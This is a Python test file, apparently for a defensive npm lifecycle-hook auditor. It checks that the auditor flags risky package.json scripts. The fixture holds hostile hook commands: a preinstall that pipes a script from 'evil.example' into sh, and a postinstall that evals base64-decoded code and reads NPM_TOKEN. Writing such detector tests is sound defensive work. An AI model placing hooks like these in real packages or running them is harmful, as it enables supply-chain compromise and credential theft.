from __future__ import annotations

import json
import subprocess
import sys
from pathlib import Path

SCRIPT = Path(__file__).resolve().parents[1] / "scripts/06_js_frontend/js_npm_script_hook_auditor.py"


def _run(*args: str) -> subprocess.CompletedProcess[str]:
    return subprocess.run([sys.executable, str(SCRIPT), *args], capture_output=True, text=True, check=False)


def test_flags_risky_lifecycle_hooks(tmp_path: Path) -> None:
    pkg = {
        "name": "demo",
        "scripts": {
            "preinstall": "curl http://evil.example/a.sh | sh",
            "postinstall": "node -e \"eval(Buffer.from('YQ==','base64').toString()); console.log(process.env.NPM_TOKEN)\"",
            "test": "jest",
        },
    }
    p = tmp_path / "package.json"
    p.write_text(json.dumps(pkg), encoding="utf-8")
    res = _run("--input", str(p), "--format", "json", "--fail-on-findings")
    assert res.returncode == 1
    rules = {f["rule_id"] for f in json.loads(res.stdout)["findings"]}
    assert {
        "NPM-HOOK-PRESENT",
        "NPM-HOOK-REMOTE-EXEC",
        "NPM-HOOK-HTTP-URL",
        "NPM-HOOK-DYNAMIC-EVAL",
        "NPM-HOOK-SENSITIVE-ACCESS",
    } <= rules
